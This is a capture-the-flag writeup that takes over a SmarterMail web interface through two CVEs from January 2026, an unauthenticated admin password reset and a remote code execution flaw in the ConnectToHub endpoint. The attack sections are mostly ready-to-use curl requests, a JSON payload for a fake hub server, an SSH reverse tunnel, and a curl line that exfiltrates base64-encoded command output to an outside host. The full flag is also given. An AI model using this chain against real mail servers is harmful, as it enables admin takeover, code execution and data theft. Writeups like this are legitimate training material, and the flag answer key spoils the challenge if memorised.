# Mail Server — CTF Writeup

**Target:** `http://3.1.224.56:10020` — SmarterMail web interface
**Flag:** `AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA}`

## Recon

- `/` redirects to `/interface/root` — an Angular SPA for **SmarterMail**.
- Version leaked in the page source: `stProductVersion = "100.0.9504"`, build "9504 (Jan 8, 2026)".
- Build 9504 is **two releases below 9511** (Jan 15, 2026), so it is vulnerable to two critical unauthenticated CVEs disclosed in January 2026.
- Port scan: only `22` (SSH) and `10020` (HTTP) open.

## Vuln 1 — CVE-2026-23760: unauthenticated password reset (admin takeover)

`POST /api/v1/auth/force-reset-password` allows anonymous requests and, with `IsSysAdmin: true`, resets a system administrator password without the old password or a reset token.

```bash
curl -X POST http://3.1.224.56:10020/api/v1/auth/force-reset-password \
  -H 'Content-Type: application/json' \
  -d '{"IsSysAdmin":"true","OldPassword":"whatever","Username":"admin",
       "NewPassword":"NewPass123!","ConfirmPassword":"NewPass123!"}'
# {"success":true,"resultCode":200}
```

`admin` was the only valid sysadmin (`svc_mail`, `administrator`, etc. all return `USER_NOT_FOUND`). Note: `authenticate-user` hangs server-side on this box, but the reset itself confirmed admin account takeover.

## Vuln 2 — CVE-2026-24423: ConnectToHub unauthenticated RCE

`POST /api/v1/settings/sysadmin/connect-to-hub` is `AllowAnonymous`. It POSTs the request JSON to `<hubAddress>/web/api/node-management/setup-initial-connection`, deserializes the reply, and runs `SystemMount.CommandMount` via `/bin/bash -c` on Linux (with sudo on non-Docker installs).

Because the target must reach back to us, I exposed a fake hub through an SSH tunnel (Pinggy free tier):

```bash
ssh -p 443 -R0:localhost:8899 qr@a.pinggy.io
# -> https://<rand>.free.pinggy.net  (forwarded to local python http.server :8899)
```

Fake hub (`/tmp/fakehub.py`) responds to `setup-initial-connection` with:

```json
{
  "ClusterID": "f0e12780-f462-4b51-a7db-149f1d56209c",
  "SharedSecret": "any-value",
  "TargetHubs": {"a": "b"},
  "IsStandby": false,
  "SystemMount": {
    "Enabled": true, "ReadOnly": false,
    "MountPath": "/tmp/htb_mount",
    "CommandMount": "<command>",
    "UseArgumentsInCommand": false
  },
  "SystemAdminUsernames": ["admin"]
}
```

Then:

```bash
curl -X POST http://3.1.224.56:10020/api/v1/settings/sysadmin/connect-to-hub \
  -H 'Content-Type: application/json' \
  -d '{"hubAddress":"https://<rand>.free.pinggy.net","oneTimePassword":"x","nodeName":"x"}'
# {"message":"Failed to mount system mount point","success":false}
# (mount verification always fails, but CommandMount already executed)
```

Commands exfiltrate output via `curl "<tunnel>/cb?d=$(... | base64 -w0)"`. Shell user: `ctfplayer` (uid 1001), in a container (`/app/MailService`, data in `/app/SystemData`, `/var/lib/smartermail`).

**Gotcha:** `ClusterID` must be a valid GUID — a malformed one makes the endpoint throw `"Encountered an exception"` before `Mount` runs.

## Flag parts

1. **Part 1** — hidden in the administrator's system messages. `/app/SystemData/settings.json` → `system_messages[7]` ("TWO_FACTOR_REQUEST" / "SECURITY DEBRIEF CVE-2026-23760"):
   `AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_`
2. **Part 2** — deeper on the host, reached via the ConnectToHub RCE. `/app/flag.txt` ("SECURITY DEBRIEF CVE-2026-24423"):
   `cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA}`

## Flag

```
AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA}
```
